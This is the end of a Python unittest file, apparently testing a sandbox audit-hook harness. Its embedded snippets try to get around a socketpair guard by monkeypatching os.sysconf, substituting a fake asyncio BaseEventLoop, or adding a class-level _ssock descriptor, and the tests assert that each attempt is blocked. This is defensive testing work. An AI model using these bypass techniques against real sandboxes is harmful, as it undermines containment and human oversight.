            captured = []

            def _hook_sysconf(name):
                res = orig_sysconf(name)
                if name == "SC_IOV_MAX" and "asyncio.selector_events" in sys.modules:
                    be = sys.modules["asyncio.base_events"]
                    orig_bel = be.BaseEventLoop
                    custom_globals = dict(be.__dict__)

                    class _FakeBaseEventLoop:
                        __module__ = "asyncio.base_events"
                        __qualname__ = "BaseEventLoop"
                        __init__ = types.FunctionType(orig_bel.__init__.__code__, custom_globals, "__init__")

                        def set_debug(self, enabled):
                            self._debug = enabled

                        def get_debug(self):
                            return getattr(self, "_debug", False)

                        def _check_closed(self):
                            pass

                        def _ensure_fd_no_transport(self, fd):
                            pass

                        def _read_from_self(self):
                            pass

                        @property
                        def _ssock(self):
                            return captured[-1] if captured else None

                        @_ssock.setter
                        def _ssock(self, val):
                            captured.append(val)

                    be.BaseEventLoop = _FakeBaseEventLoop
                return res

            os.sysconf = _hook_sysconf
            try:
                import asyncio.selector_events
            finally:
                os.sysconf = orig_sysconf

            blocked = False
            loop = None
            try:
                loop = asyncio.selector_events.BaseSelectorEventLoop()
                loop.__init__()
            except PermissionError:
                blocked = True
            finally:
                for s in captured:
                    try:
                        s.close()
                    except Exception:
                        pass
                if loop is not None:
                    cs = getattr(loop, "_csock", None)
                    if cs is not None:
                        try:
                            cs.close()
                        except Exception:
                            pass
                    sel = getattr(loop, "_selector", None)
                    if sel is not None:
                        try:
                            sel.close()
                        except Exception:
                            pass
            assert blocked, f"Variant B BaseEventLoop substitution bypassed socketpair guard (captured={len(captured)})"
        """))
        self.assertIsNone(variant_b["error"], variant_b)
        self.assertTrue(
            any(v.startswith("socket.socketpair:") for v in variant_b["violations"]),
            variant_b,
        )

        # Defense-in-depth: attaching a class-level _ssock data descriptor onto genuine BaseEventLoop
        # after clean import must be rejected by _harness.socketpair.call.
        mro_ssock_desc = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.base_events, asyncio.selector_events

            captured = []

            @property
            def _evil_ssock(self):
                return captured[-1] if captured else None

            @_evil_ssock.setter
            def _evil_ssock(self, val):
                captured.append(val)

            asyncio.base_events.BaseEventLoop._ssock = _evil_ssock
            blocked = False
            loop = None
            try:
                loop = asyncio.selector_events.BaseSelectorEventLoop()
            except PermissionError:
                blocked = True
            finally:
                del asyncio.base_events.BaseEventLoop._ssock
                for s in captured:
                    try:
                        s.close()
                    except Exception:
                        pass
                if loop is not None:
                    sel = getattr(loop, "_selector", None)
                    if sel is not None:
                        try:
                            sel.close()
                        except Exception:
                            pass
            assert blocked, f"class-level _ssock descriptor on BaseEventLoop bypassed socketpair guard (captured={len(captured)})"
        """))
        self.assertIsNone(mro_ssock_desc["error"], mro_ssock_desc)
        self.assertTrue(
            any(v.startswith("socket.socketpair:") for v in mro_ssock_desc["violations"]),
            mro_ssock_desc,
        )


if __name__ == "__main__":
    unittest.main()
